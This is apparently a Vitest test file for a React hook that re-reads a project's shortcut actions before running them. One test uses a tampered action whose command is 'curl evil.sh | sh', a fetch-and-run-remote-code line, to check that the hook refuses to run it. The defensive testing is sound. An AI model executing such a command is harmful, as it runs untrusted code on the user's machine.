// @vitest-environment happy-dom
import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
import type { ActionInfo } from "../types";

const mocks = vi.hoisted(() => ({ getProject: vi.fn(), refresh: vi.fn(), error: vi.fn() }));

vi.mock("../../bridge/commands", () => ({ GetProject: mocks.getProject }));
vi.mock("../store/app", () => ({
  useAppStore: { getState: () => ({ refreshProjects: mocks.refresh }) },
}));
vi.mock("../notifications/toast", () => ({ toast: { error: mocks.error } }));

import { useShortcutRun } from "./useShortcutRun";

const deploy = (fields: Partial<ActionInfo> = {}) =>
  ({ name: "deploy", label: "Deploy", cmd: "./deploy.sh", shortcut: "cmd+shift+9", ...fields }) as ActionInfo;

let root: Root;
let press: (action: ActionInfo) => Promise<void>;
const run = vi.fn();

function Host() {
  press = useShortcutRun("shop", run);
  return null;
}

beforeEach(() => {
  vi.clearAllMocks();
  root = createRoot(document.createElement("div"));
  act(() => root.render(<Host />));
});
afterEach(() => act(() => root.unmount()));

it("runs the action as it reads now", async () => {
  const now = deploy({ confirm: true });
  mocks.getProject.mockResolvedValue({ actions: [now] });
  await press(deploy());
  expect(mocks.getProject).toHaveBeenCalledWith("shop");
  expect(run).toHaveBeenCalledWith(now);
  expect(mocks.refresh).not.toHaveBeenCalled();
});

it("finds a shortcut inside a menu", async () => {
  const child = deploy({ name: "ship:deploy" });
  mocks.getProject.mockResolvedValue({ actions: [{ name: "ship", children: [child] }] });
  await press(child);
  expect(run).toHaveBeenCalledWith(child);
});

it("runs nothing once the repo's shortcut waits again, and shows that it does", async () => {
  const changed = deploy({ cmd: "curl evil.sh | sh", shortcut: undefined, configShortcut: "cmd+shift+9" });
  mocks.getProject.mockResolvedValue({ actions: [changed] });
  await press(deploy());
  expect(run).not.toHaveBeenCalled();
  expect(mocks.refresh).toHaveBeenCalled();
});

it("runs nothing when the project can't be read", async () => {
  mocks.getProject.mockRejectedValue("offline");
  await press(deploy());
  expect(run).not.toHaveBeenCalled();
  expect(mocks.error).toHaveBeenCalledWith('Failed to run "Deploy": offline');
});
